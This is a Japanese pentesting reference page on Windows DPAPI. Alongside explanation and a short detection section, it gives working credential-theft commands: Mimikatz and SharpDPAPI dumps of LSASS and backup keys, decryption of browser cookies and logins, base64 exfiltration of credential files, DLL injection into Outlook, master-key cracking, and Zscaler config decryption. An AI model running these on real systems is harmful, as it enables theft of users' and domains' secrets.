# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - パスワードの抽出

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>DPAPIとは

Data Protection API（DPAPI）は、主にWindowsオペレーティングシステムで**非対称秘密鍵の対称暗号化**に使用され、エントロピーの重要な要素としてユーザーまたはシステムのシークレットを利用します。この方法では、ユーザーのログオンシークレットから導出した鍵を使ってデータを暗号化できます。また、システム暗号化の場合はシステムのドメイン認証シークレットから導出した鍵を使えるため、開発者の暗号化処理が簡素化されます。その結果、開発者自身が暗号化鍵の保護を管理する必要がなくなります。

DPAPIを利用する最も一般的な方法は、**`CryptProtectData`と`CryptUnprotectData`** 関数を使うことです。これらの関数により、アプリケーションは現在ログオンしているプロセスのセキュリティコンテキストを使用してデータを暗号化・復号できます。デフォルトでは、暗号化したデータを復号できるのは、それを暗号化したユーザーまたはシステムのコンテキストだけです。<sup>[[2]](#references)[[3]](#references)</sup>

これらの関数では、暗号化と復号に使用するオプションの**エントロピーパラメーター**も指定できます。オプションのエントロピーを使って保護されたデータの復号には、同じエントロピー値が必要です。<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>ユーザーキーの生成

DPAPIは、ユーザーの資格情報からユーザー固有の値（多くの場合**プリキー**と呼ばれます）を導出します。導出方法はアカウントとオペレーティングシステムのバージョンによって異なります。たとえばImpacketは、パスワードのSHA-1ダイジェストに基づくHMAC-SHA1方式、パスワードのMD4/NTハッシュに基づく別の方式、およびProtected Users向けのPBKDF2-SHA256導出方式を試します。そのため、オフラインツールでは、平文パスワードまたは入手可能なNTハッシュのいずれからも、必要なデータを導出できることがよくあります。<sup>[[2]](#references)[[10]](#references)</sup>

特に注目すべき点は、攻撃者がユーザーのパスワードハッシュを入手できれば、次のことが可能になることです。

- そのユーザーの鍵を使って**DPAPIで暗号化されたあらゆるデータを復号する**（APIへの問い合わせは不要）
- オフラインで**パスワードのクラック**を試み、有効なDPAPIキーを生成する

DPAPIは保護されたBlobごとに新しいマスターキーを作成するのではなく、ユーザーごとに1つ以上の**マスターキー**を保持します。各マスターキーには**GUID**（グローバル一意識別子）が割り当てられ、暗号化されたBlobには、それを保護するマスターキーが記録されます。<sup>[[2]](#references)</sup>

マスターキーは **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** ディレクトリに保存されます。ここで`{SID}`はユーザーのセキュリティ識別子です。マスターキーファイルには、ユーザーの**プリキー**で保護されたデータと、ドメインユーザーの場合は**ドメインバックアップキー**で保護された復旧用データが含まれています。<sup>[[2]](#references)</sup>

なお、**マスターキーの暗号化に使うドメインキーはドメインコントローラーにあり、変更されません**。そのため、攻撃者がドメインコントローラーにアクセスできれば、ドメインバックアップキーを取得し、ドメイン内のすべてのユーザーのマスターキーを復号できます。<sup>[[2]](#references)</sup>

暗号化されたBlobのヘッダーには、データの暗号化に使われた**マスターキーのGUID**が含まれています。

> [!TIP]
> DPAPIで暗号化されたBlobは、**`01 00 00 00`** で始まります

マスターキーを探す：

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

ユーザーのマスターキーが複数ある場合、次のように表示されます。

![DPAPIとは - ユーザーキーの生成：ユーザーのマスターキーはこのような形で複数生成されます](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>マシン／システムキーの生成

これはマシンがデータを暗号化するために使用するキーです。**DPAPI_SYSTEM LSA シークレット**に基づいており、SYSTEM ユーザーのみがアクセスできる特別なキーです。このキーは、マシンレベルの認証情報やシステム全体のシークレットなど、システム自体がアクセスする必要のあるデータの暗号化に使用されます。<sup>[[2]](#references)</sup>

これらのキーには**ドメインバックアップがない**ため、ローカルでのみアクセスできます。

- **Mimikatz**では、次のコマンドで LSA シークレットをダンプしてアクセスできます：`mimikatz lsadump::secrets`
- シークレットはレジストリ内に保存されているため、管理者は**DACL のアクセス許可を変更してアクセスできます**。レジストリパスは次のとおりです：`HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- レジストリハイブからオフラインで抽出することも可能です。たとえば、対象マシンの管理者としてハイブを保存し、外部に持ち出します。

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

次に、分析用マシンでハイブから DPAPI_SYSTEM LSA シークレットを復元し、それを使ってマシンスコープの DPAPI BLOB（マシンで保護されたアプリケーションの認証情報や Wi-Fi プロファイルなど）を復号します。

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Veeam 固有の DPAPI の例：

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>DPAPI で保護されるデータ

DPAPI で保護される個人データには、次のものがあります。

- Windows の認証情報
- Internet Explorer および Google Chrome のパスワードと自動入力データ
- Outlook や Windows Mail などのアプリケーションのメールおよび内部 FTP アカウントのパスワード
- 共有フォルダー、リソース、ワイヤレスネットワーク、Windows Vault のパスワード（暗号化キーを含む）
- リモートデスクトップ接続や .NET Passport のパスワード、および各種の暗号化や認証に使用する秘密鍵
- Credential Manager で管理されるネットワークパスワード、および Skype、MSN Messenger など、CryptProtectData を使用するアプリケーション内の個人データ
- レジストリ内の暗号化された BLOB
- ...

システムで保護されるデータには、次のものがあります。
- Wi-Fi パスワード
- ...

スケジュールされたタスクのパスワードは、別個の LSA シークレットに関する問題です。[パスワードによるログオンの種類](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type)で登録されたタスクは、ローカル管理者／SYSTEM の復旧用パスワードを保存できます。S4U または対話型トークンのタスクでは、パスワードが保存されたとは限りません。タスクの実行主体とログオンの種類は、実行ユーザー名だけよりも確かな判断材料です。

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>マスターキーの抽出オプション

- ユーザーがドメイン管理者権限を持っている場合、**ドメインのバックアップキー**にアクセスして、ドメイン内のすべてのユーザーのマスターキーを復号できます。

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- ローカル管理者権限があれば、**LSASSメモリにアクセス**して、接続しているすべてのユーザーのDPAPIマスターキーとSYSTEMキーを抽出できます。

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- ユーザーがローカル管理者権限を持っている場合、**DPAPI_SYSTEM LSAシークレット**にアクセスして、マシンのマスターキーを復号できます。

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- ユーザーのパスワードまたはNTLMハッシュが分かっている場合、**ユーザーのマスターキーを直接復号**できます。

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- ユーザーとしてセッションにログインしている場合、RPCを使用してDCに問い合わせ、**マスターキーを復号するためのバックアップキーを取得**できます。ローカル管理者で、ユーザーがログイン中なら、次の方法で**ユーザーのセッショントークンを盗む**こともできます。

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Vaultの一覧表示

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>DPAPIで暗号化されたデータへのアクセス

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>DPAPIで暗号化されたデータの検索

一般ユーザーの**保護されたファイル**は次の場所にあります。

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- 上記のパスで`\Roaming\`を`\Local\`に置き換えた場所も確認してください。

列挙の例：

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)は、ファイルシステム、レジストリ、B64ブロブ内のDPAPI暗号化ブロブを検索できます。<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

同じリポジトリにある[**SharpChrome**](https://github.com/GhostPack/SharpDPAPI)を使うと、Cookieなどの機密データをDPAPIで復号できます。<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Chromium／Edge／Electronの簡単なレシピ（SharpChrome）

- 現在のユーザー：保存されたログイン情報やCookieを対話的に復号します（ユーザーコンテキストで実行すると、Credential Managerから追加キーを解決するため、Chrome 127以降のアプリバインドCookieでも動作します）。

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- ファイルしかない場合のオフライン解析：まずプロファイルの「Local State」からAES状態キーを抽出し、それを使ってCookieデータベースを復号します。

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- DPAPIドメインバックアップキー（PVK）と対象ホストの管理者権限がある場合の、ドメイン全体／リモートのトリアージ：

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- ユーザーのDPAPI事前キー／資格情報キー（LSASSから取得）がある場合は、パスワードの解析を省略し、プロファイルデータを直接復号できます。

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

説明
- 新しいChrome／Edgeのビルドでは、一部のCookieが「アプリバインド」暗号化を使用して保存される場合があります。追加のアプリバインドキーがない場合、これらの特定のCookieをオフラインで復号することはできません。対象ユーザーのコンテキストでSharpChromeを実行すると、自動的にキーを取得できます。以下で参照しているChromeセキュリティブログの記事を参照してください。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>キーとデータへのアクセス

- **SharpDPAPIを使用**して、現在のセッションのDPAPI暗号化ファイルから認証情報を取得します:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **認証情報の詳細を取得**します。暗号化データやguidMasterKeyなどが含まれます。<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **マスターキーにアクセス**する:

RPCを使用して**ドメインバックアップキー**を要求し、ユーザーのマスターキーを復号します:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

**SharpDPAPI**ツールは、マスターキーの復号に次の引数もサポートしています（`/rpc`でドメインのバックアップキーを取得したり、`/password`でプレーンテキストのパスワードを使用したり、`/pvk`でDPAPIドメイン秘密鍵ファイルを指定したりできます...）：<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **マスターキーを使用してデータを復号**する:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

**SharpDPAPI**ツールは、`credentials|vaults|rdg|keepass|triage|blob|ps`の復号にも次の引数をサポートしています（`/rpc`でドメインのバックアップキーを取得したり、`/password`でプレーンテキストのパスワードを使用したり、`/pvk`でDPAPIドメイン秘密鍵ファイルを指定したり、`/unprotect`で現在のユーザーのセッションを使用したりできます...）：<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- DPAPIのprekey/credkeyを直接使用する（パスワード不要）

LSASSをダンプできる場合、MimikatzはログオンごとのDPAPIキーを取得できることがよくあります。このキーを使えば、プレーンテキストのパスワードを知らなくてもユーザーのマスターキーを復号できます。この値をツールに直接渡します:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- **現在のユーザーセッション**を使ってデータを復号する:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Impacket dpapi.pyによるオフライン復号

対象ユーザーのSIDとパスワード（またはNTハッシュ）があれば、Impacketのdpapi.pyを使って、DPAPIマスターキーとCredential Managerのblobを完全にオフラインで復号できます。<sup>[[10]](#references)[[11]](#references)</sup>

- ディスク上のアーティファクトを特定する:
  - Credential Managerのblob：%APPDATA%\Microsoft\Credentials\<hex>
  - 対応するマスターキー：%APPDATA%\Microsoft\Protect\<SID>\{GUID}

- ファイル転送ツールが不安定な場合は、ホスト上でファイルをbase64に変換し、出力をコピーします:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- ユーザーのSIDとパスワード／ハッシュを使ってマスターキーを復号します:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- 復号したマスターキーを使って認証情報のblobを復号します:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

この手順では、Windows Credential Managerを使用するアプリに保存されたドメイン認証情報が復元できることがよくあります。管理者アカウント（例：`*_adm`）も対象です。

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>オプションのエントロピー（「サードパーティのエントロピー」）の扱い

アプリケーションによっては、`CryptProtectData`に追加の**エントロピー**値を渡します。この値がないと、正しいマスターキーが分かっていてもblobを復号できません。そのため、この方法で保護された認証情報（Microsoft Outlookや一部のVPNクライアントなど）を対象とする場合、エントロピーの取得が不可欠です。

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture)（2022）は、対象プロセス内のDPAPI関数をフックし、渡されたオプションのエントロピーを透過的に記録するユーザーモードDLLです。`outlook.exe`や`vpnclient.exe`などのプロセスに対して、**DLLインジェクション**モードでEntropyCaptureを実行すると、各エントロピーバッファを呼び出し元のプロセスおよびblobに対応付けたファイルが出力されます。キャプチャしたエントロピーは、後で**SharpDPAPI**（`/entropy:`）または**Mimikatz**（`/entropy:<file>`）に渡して、データを復号できます。<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>マスターキーのオフライン解析（Hashcat と DPAPISnoop）

Microsoftは、Windows 10 v1607（2016）から**コンテキスト3**のマスターキーフォーマットを導入しました。`hashcat` v6.2.6（2023年12月）では、ハッシュモード**22100**（DPAPIマスターキー v1 コンテキスト ）、**22101**（コンテキスト1）および**22102**（コンテキスト3）が追加され、マスターキーファイルからユーザーパスワードを直接GPUで高速解析できるようになりました。そのため、攻撃者は標的システムとやり取りせずに、辞書攻撃や総当たり攻撃を実行できます。<sup>[[7]](#references)</sup>

`DPAPISnoop`（2024）は、このプロセスを自動化します。

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

このツールはCredentialおよびVaultのblobも解析し、解読したキーで復号して、平文のパスワードをエクスポートできます。<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>他のマシンのデータへのアクセス

**SharpDPAPIとSharpChrome**では、**`/server:HOST`** オプションを指定してリモートマシンのデータにアクセスできます。もちろん、そのマシンにアクセスできる必要があります。以下の例では、**ドメインのバックアップ暗号化キーが既知**であることを前提としています。

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>SSRSレポートサーバーのデータベース接続

SQL Server Reporting Services（SSRS）ホスト上の`RSReportServer.config`には、レポートサーバーのデータベース用の暗号化された`<Dsn>`が含まれている場合があります。<sup>[[15]](#references)</sup> SSRSはこれらの接続設定を**ローカルマシンレベルのキー**で保護します。外部レポートデータソースの資格情報は、代わりにレポートサーバーデータベース内で、その対称キーを使って暗号化されます。<sup>[[14]](#references)</sup>

報告された事例では、攻撃者は`Dsn`を抽出し、Base64デコードしたバイト列を`ProtectedData.Unprotect`と`LocalMachine`スコープで復号しようとしました。<sup>[[13]](#references)</sup>

保護を行ったマシン上でSSRS構成ファイルへの読み取りアクセス権がある場合は、実際のインスタンスパスを特定し、値を確認します。例のパスはSSRS 2017以降のものです。マシンレベルの保護にSSRSサービスアカウントのコンテキストは必要ありません。<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

`Dsn`が空、または存在しない場合、この方法で復号できるものはありません。<sup>[[15]](#references)</sup> 復号された接続文字列に、必ずしも再利用可能なパスワードが含まれているとは**限りません**。SSRSはサービスアカウントを使用できます。また、構成されたドメインアカウントには、個別の`LogonUser`、`LogonDomain`、`LogonCred`設定がある場合があります。<sup>[[15]](#references)</sup>暗号化された値だけを別のマシンにコピーしても、そのマシンが元のホストの保護キーを得ることはありません。<sup>[[14]](#references)</sup>

その他のSQL Serverアクセス経路については、[MSSQLのペネトレーションテスト](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/)を参照してください。

## <span class="translation-source-anchor" id="other-tools"></span>その他のツール

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB)は、LDAPディレクトリからすべてのユーザーとコンピューターを抽出し、RPC経由でドメインコントローラーのバックアップキーを取得するツールです。このスクリプトは続いて、すべてのコンピューターのIPアドレスを解決し、各コンピューターに対してsmbclientを実行して、すべてのユーザーのDPAPI blobを取得し、ドメインバックアップキーですべてを復号します。

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

LDAPから抽出したコンピューターの一覧を使えば、知らなかった場合でも、すべてのサブネットを特定できます。!

### <span class="translation-source-anchor" id="donpapi-2x-2024-05"></span>DonPAPI 2.x（2024年5月）

[**DonPAPI**](https://github.com/login-securite/DonPAPI)は、DPAPIで保護されたシークレットを自動的にダンプできます。2.xリリースでは、次の機能が導入されました。<sup>[[9]](#references)</sup>

* 数百台のホストからBlobを並列収集
* **コンテキスト3**のマスターキーの解析と、Hashcatによる自動クラッキング連携
* Chromeの「App-Bound」暗号化Cookieに対応（次のセクションを参照）
* エンドポイントを繰り返しポーリングし、新たに作成されたBlobとの差分を取得する新しい **`--snapshot`** モード 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop)は、マスターキー／資格情報／Vaultファイルを解析し、Hashcat／JtR形式で出力できるC#パーサーです。また、オプションでクラッキングを自動実行できます。Windows 11 24H1までのマシンおよびユーザーのマスターキー形式に完全対応しています。<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>一般的な検知項目

- `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`、`C:\Users\*\AppData\Roaming\Microsoft\Credentials\*`など、DPAPI関連ディレクトリ内のファイルへのアクセス。
    - 特に、**C$** や**ADMIN$** などのネットワーク共有からのアクセス。
- LSASSメモリへのアクセスやマスターキーのダンプに**Mimikatz**、**SharpDPAPI**などのツールを使用。
- イベント**4662**：*オブジェクトに対して操作が実行されました* – **`BCKUPKEY`** オブジェクトへのアクセスと関連付けられる場合があります。
- プロセスが*SeTrustedCredManAccessPrivilege*（資格情報マネージャー）を要求した場合のイベント**4673/4674**

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>2023～2025年の脆弱性とエコシステムの変化

* **CVE-2023-36004 – Windows DPAPIセキュアチャネルのスプーフィング**（2023年11月）。ネットワークアクセス権を持つ攻撃者は、ドメイン参加済みのメンバーをだまして悪意のあるDPAPIバックアップキーを取得させ、ユーザーのマスターキーを復号できる可能性がありました。2023年11月の累積更新プログラムで修正済みです。管理者は、ドメインコントローラーとワークステーションに最新の更新プログラムが適用されていることを確認してください。<sup>[[4]](#references)</sup>
* **Chrome 127の「App-Bound」Cookie暗号化**（2024年7月）では、従来のDPAPIのみの保護が、ユーザーの**資格情報マネージャー**に保存される追加キーを用いる方式に置き換えられました。Cookieをオフラインで復号するには、DPAPIマスターキーと**GCMでラップされたApp-Boundキー**の両方が必要になりました。SharpChrome v2.3およびDonPAPI 2.xは、ユーザーコンテキストで実行すると追加キーを復元できます。<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>事例：Zscaler Client Connector – SIDから導出されるカスタムエントロピー

Zscaler Client Connectorは、複数の構成ファイルを`C:\ProgramData\Zscaler`以下に保存します（例：`config.dat`、`users.dat`、`*.ztc`、`*.mtt`、`*.mtc`、`*.mtp`）。各ファイルは**DPAPI（マシンスコープ）** で暗号化されていますが、ベンダーはディスク上に保存する代わりに、*実行時に計算される* **カスタムエントロピー**を使用します。<sup>[[1]](#references)</sup>

エントロピーは、次の2つの要素から再構築されます：

1. `ZSACredentialProvider.dll`に埋め込まれたハードコードされたシークレット。
2. 構成が属する Windows アカウントの **SID**。

DLL に実装されたアルゴリズムは、次のものと同等です。

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

シークレットはディスクから読み取れる DLL に埋め込まれているため、**SYSTEM 権限を持つローカル攻撃者なら、任意の SID のエントロピーを再生成し**、オフラインで BLOB を復号できます。

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

復号すると、完全な JSON 構成が得られます。これには、すべての**デバイス姿勢チェック**とその期待値が含まれており、クライアント側のバイパスを試みる際に非常に有用な情報です。

> ヒント: その他の暗号化された成果物（`*.mtt`、`*.mtp`、`*.mtc`、`*.ztc`）は、エントロピー（`16` バイトのゼロ）を**使用せずに** DPAPI で保護されています。そのため、SYSTEM 権限を取得すれば、`ProtectedData.Unprotect` で直接復号できます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Synacktiv – ゼロトラストを信頼すべきか？Zscaler の姿勢チェックをバイパスする](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI シークレット。DPAPI のセキュリティ分析とデータ復旧](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Mimikatz と C++ を使った DPAPI 暗号化シークレットの読み取り](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI（データ保護アプリケーション プログラミング インターフェイス）のスプーフィング脆弱性](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Windows 上の Chrome Cookie のセキュリティ強化](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: DPAPI のオプション エントロピーを簡単に抽出](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [hashcat v6.2.6 リリースノート](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub リポジトリ](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI プロジェクトページ](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacketのdpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: AD ACL の悪用、KeePassXC の Argon2 クラッキング、DPAPI の復号による DC 管理者権限の取得](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – 使用方法とオプション](https://github.com/GhostPack/SharpDPAPI)
- [13] [実環境で確認された CyberStrikeAI: 組織に対する現実の攻撃での AI の利用](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - 暗号化されたレポート サーバー データの保存](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
